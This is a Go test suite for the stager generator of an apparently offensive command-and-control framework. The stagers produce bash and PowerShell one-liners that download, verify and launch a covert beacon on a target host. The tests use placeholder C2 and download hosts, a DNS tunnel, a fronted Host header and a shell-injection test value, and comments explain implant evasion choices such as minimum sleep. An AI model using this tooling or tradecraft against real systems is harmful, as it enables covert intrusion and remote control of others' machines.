package stager

// The stagers had no test, and they are the one package whose output is a
// *script the operator pastes into a shell on somebody else's host*.  That
// changes what a test has to check: it is not enough that the string is
// non-empty, because a broken stager is a string that looks fine and does not
// run.  So each test below either executes what it can (the rendered bash goes
// through `sh -n`, and the real script runs with a stub on the path) or reads
// the rendered text against a rule that is written down where the beacon lives.
//
// The faults these tests were written for:
//
//   - PowerShell rendered `-ArgumentList '-server','$env:UMBRA_SERVER'`.  Both
//     arguments are in single quotes, which PowerShell does not expand, so the
//     beacon was started with the literal text `$env:UMBRA_SERVER` as its
//     server -- and `-server` is a flag the Go beacon does not have at all
//     (`-server` is the flag; the Rust beacon accepts `--server` or `-s` and
//     refuses anything else).  Every Windows stager in the tree started a
//     beacon that could not work.
//
//   - The POSIX stager proved the digest with `sha256sum`, which is a GNU
//     tool: macOS ships `shasum -a 256` and no `sha256sum` at all, so every
//     macOS stager that checked a digest failed at the check.
//
//   - Jitter was documented as 0..90 percent in the configuration, and the
//     stager turned every negative value into 20 -- the opposite of clamping.
//
// What the tests do *not* prove: that a rendered one-liner survives the shell
// of a real Windows host.  There is no PowerShell here.  The Windows side is
// checked by reading the rules the generated text has to follow, and that is
// recorded as NOT VERIFIED rather than dressed up.

import (
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"strings"
	"testing"
	"time"
)

// ---------------------------------------------------------------------------
// helpers
// ---------------------------------------------------------------------------

// base is a valid set of options for the download stager.
func base() Options {
	return Options{
		Platform:  PlatformLinux,
		Transport: TransportTCP,
		Server:    "10.0.0.5:9000",
		URL:       "http://files.example/beacon",
		Mode:      ModeDownload,
		PSK:       []byte("0123456789abcdef"),
		AgentID:   "agent-1",
	}
}

func mustRender(t *testing.T, o Options) string {
	t.Helper()
	out, err := Render(o)
	if err != nil {
		t.Fatalf("render: %v", err)
	}
	if out == "" {
		t.Fatal("the stager is empty")
	}
	return out
}

// envValue reads one variable out of a rendered bash script.
func envValue(t *testing.T, script, name string) string {
	t.Helper()
	re := regexp.MustCompile(`(?m)(?:^|;)` + regexp.QuoteMeta(name) + `=(.*?);export ` + regexp.QuoteMeta(name) + `;`)
	m := re.FindStringSubmatch(script)
	if m == nil {
		t.Fatalf("the script does not export %s:\n%s", name, script)
	}
	// The value is single quoted for the shell, as every value is.
	return strings.TrimSuffix(strings.TrimPrefix(m[1], "'"), "'")
}

// ---------------------------------------------------------------------------
// the shape of every stager
// ---------------------------------------------------------------------------

// TestEveryPlatformEveryTransportAndEveryModeRenders.
//
// Twenty-four shapes per platform is not a lot to ask: a combination that
// returns an error is a stager the operator cannot build, and a combination
// that returns an empty string is one that fails silently in a shell.
func TestEveryPlatformEveryTransportAndEveryModeRenders(t *testing.T) {
	platforms := []string{PlatformWindows, PlatformLinux, PlatformMacOS}
	transports := []string{TransportTCP, TransportHTTP, TransportWS, TransportDNS, TransportSMTP, TransportS3, TransportDoh}
	modes := []string{ModeDownload, ModeStore, ModeOffline, ModeShim}

	for _, platform := range platforms {
		for _, transport := range transports {
			for _, mode := range modes {
				o := base()
				o.Platform = platform
				o.Transport = transport
				o.Mode = mode
				o.SHA256 = strings.Repeat("ab", 32)
				o.Payload = []byte("\x7fELF not really a beacon")
				o.StoreName = "beacon.bin"
				o.StoreBase = "https://c2.example:8443"
				o.DNSResolver = "10.0.0.53:53"
				o.DNSDomain = "tunnel.example.com"
				o.SMTPAddr = "10.0.0.5:25"
				o.POP3Addr = "10.0.0.5:110"
				o.S3Endpoint = "s3.example"
				o.S3Region = "eu-central-1"
				o.S3TasksBucket = "tasks"
				o.S3ResultsBucket = "results"
				o.DohURL = "https://resolver.example/dns-query"
				out, err := Render(o)
				if err != nil {
					t.Errorf("%s/%s/%s: %v", platform, transport, mode, err)
					continue
				}
				if strings.TrimSpace(out) == "" {
					t.Errorf("%s/%s/%s: the stager is empty", platform, transport, mode)
				}
				if strings.Contains(out, "UMBRA_PSK=;") || strings.Contains(out, "$env:UMBRA_PSK=;") {
					t.Errorf("%s/%s/%s: the key was rendered empty", platform, transport, mode)
				}
			}
		}
	}
}

// TestTheKeyIsInTheStagerAndNowhereElse: the stager carries the PSK because
// the host has to have it, and it is hex so a shell cannot mistake a byte for
// syntax.
func TestTheKeyIsInTheStagerAndNowhereElse(t *testing.T) {
	o := base()
	o.PSK = []byte{0x00, 0xff, 0x10, ' ', '\'', '"', '$', '`', '\n', ';'}
	script := mustRender(t, o)
	want := hex.EncodeToString(o.PSK)
	if !strings.Contains(script, "UMBRA_PSK='"+want+"'") {
		t.Fatalf("the key is not in the script as hex %s:\n%s", want, script)
	}
	// And the raw bytes are not, not even the printable ones: a script that
	// carries the key twice is a script that leaks it twice.
	if strings.Contains(script, string(o.PSK)) {
		t.Fatal("the raw key bytes are in the script")
	}
}

// ---------------------------------------------------------------------------
// the POSIX stagers
// ---------------------------------------------------------------------------

// TestThePOSIXStagerIsValidShellSyntax.  `sh -n` parses without running: a
// stager that does not parse is a stager that fails on the host.
func TestThePOSIXStagerIsValidShellSyntax(t *testing.T) {
	shell, err := exec.LookPath("sh")
	if err != nil {
		t.Skip("no sh on this machine")
	}
	for _, platform := range []string{PlatformLinux, PlatformMacOS} {
		for _, mode := range []string{ModeDownload, ModeStore, ModeOffline, ModeShim} {
			o := base()
			o.Platform = platform
			o.Mode = mode
			o.SHA256 = strings.Repeat("00", 32)
			o.Payload = []byte("payload")
			o.StoreName = "beacon.bin"
			o.StoreBase = "https://c2.example"
			script := mustRender(t, o)
			cmd := exec.Command(shell, "-n")
			cmd.Stdin = strings.NewReader(script)
			if out, err := cmd.CombinedOutput(); err != nil {
				t.Errorf("%s/%s does not parse: %v\n%s\n%s", platform, mode, err, out, script)
			}
		}
	}
}

// TestTheDigestCheckUsesTheToolThePlatformHas.
//
// macOS has no `sha256sum`: it is a GNU coreutils tool, and what the platform
// ships is `shasum -a 256`.  The macOS stager checked the digest with
// sha256sum, so the check failed with "command not found" -- and because the
// script starts with `set -e`, that is the end of the stager.
func TestTheDigestCheckUsesTheToolThePlatformHas(t *testing.T) {
	o := base()
	o.Platform = PlatformLinux
	o.SHA256 = strings.Repeat("ab", 32)
	linux := mustRender(t, o)
	if !strings.Contains(linux, `sha256sum "$t"`) {
		t.Fatalf("the linux stager does not run sha256sum over the file:\n%s", linux)
	}

	o.Platform = PlatformMacOS
	mac := mustRender(t, o)
	if strings.Contains(mac, "sha256sum") {
		t.Fatalf("the macOS stager uses sha256sum, which macOS does not have:\n%s", mac)
	}
	if !strings.Contains(mac, "shasum -a 256") {
		t.Fatalf("the macOS stager does not use shasum -a 256:\n%s", mac)
	}
	// The same check has to hold for every POSIX shape that verifies a
	// digest, not just for the download one.
	for _, mode := range []string{ModeDownload, ModeStore, ModeOffline, ModeShim} {
		o.Mode = mode
		o.Payload = []byte("payload")
		o.StoreName = "beacon.bin"
		o.StoreBase = "https://c2.example"
		script := mustRender(t, o)
		if strings.Contains(script, "sha256sum") {
			t.Errorf("%s on macOS uses sha256sum:\n%s", mode, script)
		}
	}
}

// TestThePOSIXStagerRuns: the rendered script is *executed*, ten times,
// against a stub that stands in for curl and for the beacon.
//
// This is the test that says the stager works, not only that it parses.  The
// stub records the arguments it was called with and writes the payload, and
// the script then has to run the payload with the environment the beacon
// expects.  Nothing here touches the network: `curl` is the stub.
func TestThePOSIXStagerRuns(t *testing.T) {
	dir := t.TempDir()
	payload := []byte("#!/bin/sh\necho \"$UMBRA_SERVER|$UMBRA_TRANSPORT|$UMBRA_PSK|$UMBRA_SLEEP\"\n")
	payloadPath := filepath.Join(dir, "beacon")
	if err := os.WriteFile(payloadPath, payload, 0o755); err != nil {
		t.Fatal(err)
	}
	sum := sha256Hex(payload)

	// The stub curl: the `-o` argument gets a copy of the payload.
	curl := filepath.Join(dir, "curl")
	stub := "#!/bin/sh\n" +
		"out=\"\"\n" +
		"while [ $# -gt 0 ]; do\n" +
		"  case \"$1\" in -o) shift; out=\"$1\";; esac\n" +
		"  shift\n" +
		"done\n" +
		"cat \"$UMBRA_TEST_PAYLOAD\" > \"$out\"\n"
	if err := os.WriteFile(curl, []byte(stub), 0o755); err != nil {
		t.Fatal(err)
	}

	// The script starts the beacon in the background and does not wait for
	// it, which is what a stager should do.  The stub beacon therefore
	// writes what it sees to a file and the test waits for the file, rather
	// than reading the output of a process the script has already left
	// behind.
	seen := filepath.Join(dir, "seen.txt")
	payload = []byte("#!/bin/sh\nprintf '%s|%s|%s|%s' \"$UMBRA_SERVER\" \"$UMBRA_TRANSPORT\" \"$UMBRA_PSK\" \"$UMBRA_SLEEP\" > " + seen + "\n")
	if err := os.WriteFile(payloadPath, payload, 0o755); err != nil {
		t.Fatal(err)
	}
	sum = sha256Hex(payload)

	o := base()
	o.PSK = []byte("0123456789abcdef")
	o.SHA256 = sum
	script := mustRender(t, o)
	// Ten times, because the fault this test was written for is a race: the
	// launch was `"$t" &` followed by `rm -f "$t"`, and the shell reads the
	// script when it execs it.  When the removal won, the beacon never
	// started -- and a single run passed half the time.  A test of a race
	// that runs once is a coin.
	const runs = 10
	for run := 0; run < runs; run++ {
		_ = os.Remove(seen)
		cmd := exec.Command("sh", "-c", script)
		cmd.Dir = dir
		cmd.Env = append(os.Environ(),
			"PATH="+dir+":"+os.Getenv("PATH"),
			"UMBRA_TEST_PAYLOAD="+payloadPath,
		)
		out, err := cmd.CombinedOutput()
		if err != nil {
			t.Fatalf("run %d: the stager failed to run: %v\n%s\n%s", run, err, out, script)
		}
		// The payload writes `seen` with a shell redirection, and a
		// redirection *creates* the file before `printf` puts anything in
		// it.  So "the file exists" is not "the write finished": a reader
		// that stops at the first successful ReadFile can see a zero-byte
		// file and compare against nothing.  That is not hypothetical -- it
		// is what failed in CI under load while passing 240 runs locally,
		// and it read as a stager fault ("the beacon never saw the
		// server") when the stager had done nothing wrong.
		//
		// The wait is for *content*, not for existence, and it also gives
		// up after three seconds instead of reporting whatever it had.
		var got []byte
		deadline := time.Now().Add(3 * time.Second)
		for time.Now().Before(deadline) {
			if data, err := os.ReadFile(seen); err == nil && len(data) > 0 {
				got = data
				break
			}
			time.Sleep(2 * time.Millisecond)
		}
		for _, want := range []string{o.Server, TransportTCP, hex.EncodeToString(o.PSK), "5"} {
			if !strings.Contains(string(got), want) {
				t.Fatalf("run %d: the beacon did not see %q in its environment: %q", run, want, got)
			}
		}
	}
}

// TestTheStagerStopsWhenTheDigestIsWrong.
//
// The digest is the one thing that stands between a download and whatever the
// host serves today.  A stager that runs the payload anyway is a stager that
// verifies nothing, so this test serves the wrong bytes and insists that the
// beacon is not executed.
func TestTheStagerStopsWhenTheDigestIsWrong(t *testing.T) {
	dir := t.TempDir()
	payload := []byte("#!/bin/sh\necho RAN\n")
	payloadPath := filepath.Join(dir, "beacon")
	if err := os.WriteFile(payloadPath, payload, 0o755); err != nil {
		t.Fatal(err)
	}
	curl := filepath.Join(dir, "curl")
	stub := "#!/bin/sh\nout=\"\"\nwhile [ $# -gt 0 ]; do\n  case \"$1\" in -o) shift; out=\"$1\";; esac\n  shift\ndone\ncat \"$UMBRA_TEST_PAYLOAD\" > \"$out\"\n"
	if err := os.WriteFile(curl, []byte(stub), 0o755); err != nil {
		t.Fatal(err)
	}

	o := base()
	o.SHA256 = strings.Repeat("00", 32) // not the digest of the payload
	script := mustRender(t, o)
	cmd := exec.Command("sh", "-c", script)
	cmd.Dir = dir
	cmd.Env = append(os.Environ(), "PATH="+dir+":"+os.Getenv("PATH"), "UMBRA_TEST_PAYLOAD="+payloadPath)
	out, err := cmd.CombinedOutput()
	if err == nil {
		t.Fatalf("the stager ran a payload whose digest did not match:\n%s\n%s", out, script)
	}
	if strings.Contains(string(out), "RAN") {
		t.Fatalf("the payload ran anyway:\n%s", out)
	}
}

// TestThePOSIXStagerSurvivesAQuoteInTheServer.
//
// The server address, the agent id and the URL are the operator's, and a
// quote in one of them must not be able to close the quoting of the script.
// Everything that reaches a shell goes through one rule, and this is the rule
// being asked directly.
func TestThePOSIXStagerSurvivesAQuoteInTheServer(t *testing.T) {
	o := base()
	o.Server = "10.0.0.5:9000'; touch /tmp/umbra-pwned; echo '"
	o.Transport = TransportHTTP
	o.HTTPPath = "/api'; touch /tmp/umbra-pwned-2; echo '"
	o.PSK = []byte("0123456789abcdef")
	script := mustRender(t, o)
	// The value is inside single quotes, where no shell expands or splits
	// anything: the quote itself is closed, escaped and reopened, so the
	// text `; touch /tmp/umbra-pwned;` is data.  What must not appear is
	// the bare sequence that would end the string.
	if strings.Contains(script, "9000'; touch") {
		t.Fatalf("the operator's quote escaped its string:\n%s", script)
	}
	if !strings.Contains(script, `9000'\''; touch`) {
		t.Fatalf("the quote was not closed and reopened:\n%s", script)
	}
	shell, err := exec.LookPath("sh")
	if err != nil {
		t.Skip("no sh")
	}
	cmd := exec.Command(shell, "-n")
	cmd.Stdin = strings.NewReader(script)
	if out, err := cmd.CombinedOutput(); err != nil {
		t.Fatalf("the quoted stager does not parse: %v\n%s\n%s", err, out, script)
	}
	// The value still has to arrive whole: the shell is expected to see the
	// text, not a mangled version of it.
	if !strings.Contains(script, "umbra-pwned") {
		t.Fatal("the value was silently dropped instead of quoted")
	}
}

// ---------------------------------------------------------------------------
// the Windows stagers
// ---------------------------------------------------------------------------

// TestThePowerShellStagerStartsTheBeaconWithItsEnvironment.
//
// PowerShell expands variables inside double quotes and not inside single
// quotes.  The old script passed '-server','$env:UMBRA_SERVER' -- single
// quotes, so the beacon was handed the literal text.  And `-server` is a flag
// the Rust beacon does not accept at all ("unknown argument"), while the Go
// beacon reads its configuration from the environment.
//
// So the rule is: the beacon is started with no arguments and reads the
// environment the script exported, and every argument that is rendered as a
// PowerShell expression is in double quotes.
func TestThePowerShellStagerStartsTheBeaconWithItsEnvironment(t *testing.T) {
	for _, mode := range []string{ModeDownload, ModeStore, ModeOffline} {
		o := base()
		o.Platform = PlatformWindows
		o.Mode = mode
		o.SHA256 = strings.Repeat("ab", 32)
		o.Payload = []byte("MZ")
		o.StoreName = "beacon.exe"
		o.StoreBase = "https://c2.example"
		script := mustRender(t, o)

		if strings.Contains(script, "'$env:") {
			t.Errorf("%s: a variable is in single quotes, where PowerShell does not expand it:\n%s", mode, script)
		}
		if strings.Contains(script, "-server") {
			t.Errorf("%s: the beacon is started with -server, which the Rust beacon refuses and the Go beacon reads from the environment:\n%s", mode, script)
		}
		if !strings.Contains(script, "Start-Process -FilePath $t") {
			t.Errorf("%s: the beacon is not started from the downloaded file:\n%s", mode, script)
		}
		// The environment has to be exported before the process starts: a
		// child does not inherit a variable that is set after it.
		start := strings.Index(script, "Start-Process")
		for _, name := range []string{"UMBRA_SERVER", "UMBRA_PSK", "UMBRA_TRANSPORT"} {
			at := strings.Index(script, "$env:"+name+"=")
			if at < 0 {
				t.Errorf("%s: %s is not exported:\n%s", mode, name, script)
				continue
			}
			if at > start {
				t.Errorf("%s: %s is exported after the process starts, so the beacon never sees it:\n%s", mode, name, script)
			}
		}
	}
}

// TestThePowerShellStagerQuotesTheValuesItWrites.
//
// A value that contains a single quote ends a single quoted PowerShell string:
// `'o'brien'` is `o` then `brien` then an unterminated string, and the script
// is a syntax error -- at best.  Every literal the script writes is escaped by
// doubling the quote, which is how PowerShell escapes one.
func TestThePowerShellStagerQuotesTheValuesItWrites(t *testing.T) {
	o := base()
	o.Platform = PlatformWindows
	o.Mode = ModeDownload
	o.URL = "http://files.example/it's-a-beacon"
	o.AgentID = "o'brien"
	script := mustRender(t, o)
	if strings.Contains(script, "it's") {
		t.Fatalf("an unescaped quote reached the script:\n%s", script)
	}
	if !strings.Contains(script, "it''s") {
		t.Fatalf("the quote was not escaped the PowerShell way:\n%s", script)
	}
	// The pair of quotes is even: a script with an odd count of single quotes
	// outside comments does not parse.
	if strings.Count(script, "'")%2 != 0 {
		t.Fatalf("the number of single quotes is odd:\n%s", script)
	}
}

// TestThePowerShellStagerChecksTheDigestBeforeItRuns.
func TestThePowerShellStagerChecksTheDigestBeforeItRuns(t *testing.T) {
	o := base()
	o.Platform = PlatformWindows
	o.Mode = ModeDownload
	o.SHA256 = strings.ToUpper(strings.Repeat("ab", 32))
	script := mustRender(t, o)
	check := strings.Index(script, "Get-FileHash")
	start := strings.Index(script, "Start-Process")
	if check < 0 {
		t.Fatalf("no digest check:\n%s", script)
	}
	if start < 0 || check > start {
		t.Fatalf("the digest is checked after the beacon starts, or not at all:\n%s", script)
	}
	if !strings.Contains(script, strings.ToLower(o.SHA256)) {
		t.Fatalf("the digest is not compared in one case:\n%s", script)
	}
	// A mismatch has to stop the script: `throw` under `Stop` is the only
	// thing that does.
	if !strings.Contains(script, "throw") {
		t.Fatalf("a mismatch does not stop the stager:\n%s", script)
	}
}

// TestTheShimProvesTheDigestAndHandsBackThePath.
func TestTheShimProvesTheDigestAndHandsBackThePath(t *testing.T) {
	for _, platform := range []string{PlatformWindows, PlatformLinux, PlatformMacOS} {
		o := base()
		o.Platform = platform
		o.Mode = ModeShim
		o.SHA256 = strings.Repeat("cd", 32)
		script := mustRender(t, o)
		if platform == PlatformWindows {
			if !strings.Contains(script, "Write-Output $t") {
				t.Errorf("the windows shim does not print the path:\n%s", script)
			}
			if strings.Contains(script, "Start-Process") {
				t.Errorf("the shim runs the payload; it is the check on its own:\n%s", script)
			}
			continue
		}
		if !strings.Contains(script, "printf '%s' \"$t\"") {
			t.Errorf("the POSIX shim does not print the path:\n%s", script)
		}
		if strings.Contains(script, "$t\" >/dev/null") {
			t.Errorf("the shim runs the payload; it is the check on its own:\n%s", script)
		}
	}
	// A shim without a digest is a shim that proves nothing.
	o := base()
	o.Mode = ModeShim
	o.SHA256 = ""
	if _, err := Render(o); err == nil {
		t.Fatal("a shim without a digest was rendered")
	}
	// And without a url there is nothing to fetch.
	o.SHA256 = strings.Repeat("cd", 32)
	o.URL = ""
	if _, err := Render(o); err == nil {
		t.Fatal("a shim without a url was rendered")
	}
}

// ---------------------------------------------------------------------------
// the small rules
// ---------------------------------------------------------------------------

// TestTheStagerRefusesWhatItCannotBuild.
func TestTheStagerRefusesWhatItCannotBuild(t *testing.T) {
	cases := map[string]func(o *Options){
		"no platform":      func(o *Options) { o.Platform = "" },
		"bad platform":     func(o *Options) { o.Platform = "plan9" },
		"bad transport":    func(o *Options) { o.Transport = "carrier-pigeon" },
		"bad mode":         func(o *Options) { o.Mode = "telepathy" },
		"no server":        func(o *Options) { o.Server = "" },
		"offline, empty":   func(o *Options) { o.Mode = ModeOffline },
		"download, no url": func(o *Options) { o.URL = "" },
		"store, no name":   func(o *Options) { o.Mode = ModeStore; o.StoreBase = "https://c2" },
		"store, no base":   func(o *Options) { o.Mode = ModeStore; o.StoreName = "b" },
	}
	for name, mutate := range cases {
		o := base()
		mutate(&o)
		if _, err := Render(o); err == nil {
			t.Errorf("%s: a stager that cannot work was rendered", name)
		}
	}
	// The defaults, on the other hand, have to fill in.
	o := Options{Platform: PlatformLinux, Server: "10.0.0.5:9000", URL: "http://x/y", PSK: []byte("k")}
	if err := o.Validate(); err != nil {
		t.Fatalf("the defaults: %v", err)
	}
	if o.Transport != TransportTCP || o.Mode != ModeDownload || o.HTTPPath == "" || o.Sleep <= 0 {
		t.Fatalf("the defaults were not filled in: %+v", o)
	}
}

// TestTheBashStagerRefusesWindowsAndThePowerShellStagerTheRest.
func TestTheBashStagerRefusesWindowsAndThePowerShellStagerTheRest(t *testing.T) {
	o := base()
	o.Platform = PlatformWindows
	if _, err := Bash(o); err == nil {
		t.Fatal("bash rendered a windows stager")
	}
	o.Platform = PlatformLinux
	if _, err := PowerShell(o); err == nil {
		t.Fatal("powershell rendered a linux stager")
	}
	if _, err := Render(base()); err != nil {
		t.Fatalf("Render on linux: %v", err)
	}
}

// TestTheStoreURLIsBuiltFromTheBase.
func TestTheStoreURLIsBuiltFromTheBase(t *testing.T) {
	cases := map[string]string{
		"https://c2.example":   "https://c2.example" + StoreRoute + "beacon.bin",
		"https://c2.example/":  "https://c2.example" + StoreRoute + "beacon.bin",
		"c2.example:8443":      "http://c2.example:8443" + StoreRoute + "beacon.bin",
		"http://10.0.0.5:8080": "http://10.0.0.5:8080" + StoreRoute + "beacon.bin",
	}
	for in, want := range cases {
		o := base()
		o.Mode = ModeStore
		o.StoreBase = in
		o.StoreName = "beacon.bin"
		got, err := o.PayloadURL()
		if err != nil {
			t.Errorf("%s: %v", in, err)
			continue
		}
		if got != want {
			t.Errorf("the store url of %q is %q, want %q", in, got, want)
		}
	}
}

// TestTheOfflineStagerCarriesThePayloadWhole: the base64 in the script has to
// decode to the bytes that went in, or the host runs half a beacon.
func TestTheOfflineStagerCarriesThePayloadWhole(t *testing.T) {
	payload := []byte{0x00, 0x01, 0xfe, 0xff, 'M', 'Z'}
	for _, platform := range []string{PlatformWindows, PlatformLinux, PlatformMacOS} {
		o := base()
		o.Platform = platform
		o.Mode = ModeOffline
		o.Payload = payload
		script := mustRender(t, o)
		want := base64.StdEncoding.EncodeToString(payload)
		if !strings.Contains(script, want) {
			t.Errorf("%s: the payload is not in the script as base64:\n%s", platform, script)
		}
	}
}

// TestTheJitterFollowsTheConfigurationRule.
//
// The configuration says jitter is a percentage between 0 and 90.  The stager
// turned a *negative* jitter into 20 -- the one value that is least like what
// the operator asked for -- and let everything else through.
func TestTheJitterFollowsTheConfigurationRule(t *testing.T) {
	for _, tc := range []struct{ in, want int }{
		{-5, 20}, {0, 0}, {5, 5}, {90, 90}, {91, 20}, {1000, 20},
	} {
		o := base()
		o.Jitter = tc.in
		script := mustRender(t, o)
		if got := envValue(t, script, "UMBRA_JITTER"); got != itoa(tc.want) {
			t.Errorf("jitter %d became %s, want %d", tc.in, got, tc.want)
		}
	}
}

// TestTheSleepIsAMinimumNotAZero.  A beacon with a sleep of zero polls as fast
// as the network allows, which is how an implant is found.
func TestTheSleepIsAMinimumNotAZero(t *testing.T) {
	for _, in := range []int{0, -1} {
		o := base()
		o.Sleep = in
		script := mustRender(t, o)
		if got := envValue(t, script, "UMBRA_SLEEP"); got != "5" {
			t.Errorf("sleep %d became %s, want 5", in, got)
		}
	}
}

// TestEveryTransportRendersItsOwnEnvironment.  The beacon reads the variables
// of its transport and nothing else; a stager that exports the wrong ones is a
// beacon that dials the wrong place.
func TestEveryTransportRendersItsOwnEnvironment(t *testing.T) {
	cases := map[string][]string{
		TransportHTTP: {"UMBRA_HTTP_PATH"},
		TransportWS:   {"UMBRA_WS_PATH"},
		TransportDNS:  {"UMBRA_DNS_RESOLVER", "UMBRA_DNS_DOMAIN"},
		TransportSMTP: {"UMBRA_SMTP_ADDR", "UMBRA_POP3_ADDR"},
		TransportS3:   {"UMBRA_S3_ENDPOINT", "UMBRA_S3_REGION", "UMBRA_S3_TASKS_BUCKET", "UMBRA_S3_RESULTS_BUCKET"},
		TransportDoh:  {"UMBRA_DOH_URL", "UMBRA_DNS_DOMAIN"},
	}
	for transport, names := range cases {
		o := base()
		o.Transport = transport
		o.HTTPPath = "/h"
		o.WSPath = "/w"
		o.DNSResolver = "10.0.0.53:53"
		o.DNSDomain = "tunnel.example.com"
		o.SMTPAddr = "10.0.0.5:25"
		o.POP3Addr = "10.0.0.5:110"
		o.S3Endpoint = "s3.example"
		o.S3Region = "r"
		o.S3TasksBucket = "t"
		o.S3ResultsBucket = "s"
		o.DohURL = "https://resolver.example/dns-query"
		o.HTTPProfile = "media"
		o.HTTPHostHeader = "front.example"
		script := mustRender(t, o)
		for _, name := range names {
			envValue(t, script, name)
		}
		// And no other transport's variables.  A variable the transport
		// names itself is exempt: the tunnel domain belongs to dns and
		// to doh alike, and it is in both lists on purpose.
		own := map[string]bool{}
		for _, name := range names {
			own[name] = true
		}
		for other, otherNames := range cases {
			if other == transport {
				continue
			}
			for _, name := range otherNames {
				if own[name] {
					continue
				}
				if strings.Contains(script, name+"=") {
					t.Errorf("%s exported %s, which belongs to %s", transport, name, other)
				}
			}
		}
	}
}

// itoa is strconv.Itoa without the import, kept local so the test reads as one
// block.
func itoa(v int) string {
	if v == 0 {
		return "0"
	}
	neg := v < 0
	if neg {
		v = -v
	}
	var digits []byte
	for v > 0 {
		digits = append([]byte{byte('0' + v%10)}, digits...)
		v /= 10
	}
	if neg {
		return "-" + string(digits)
	}
	return string(digits)
}

// sha256Hex is the digest of a payload, in the form the stager compares.
func sha256Hex(data []byte) string {
	sum := sha256.Sum256(data)
	return hex.EncodeToString(sum[:])
}
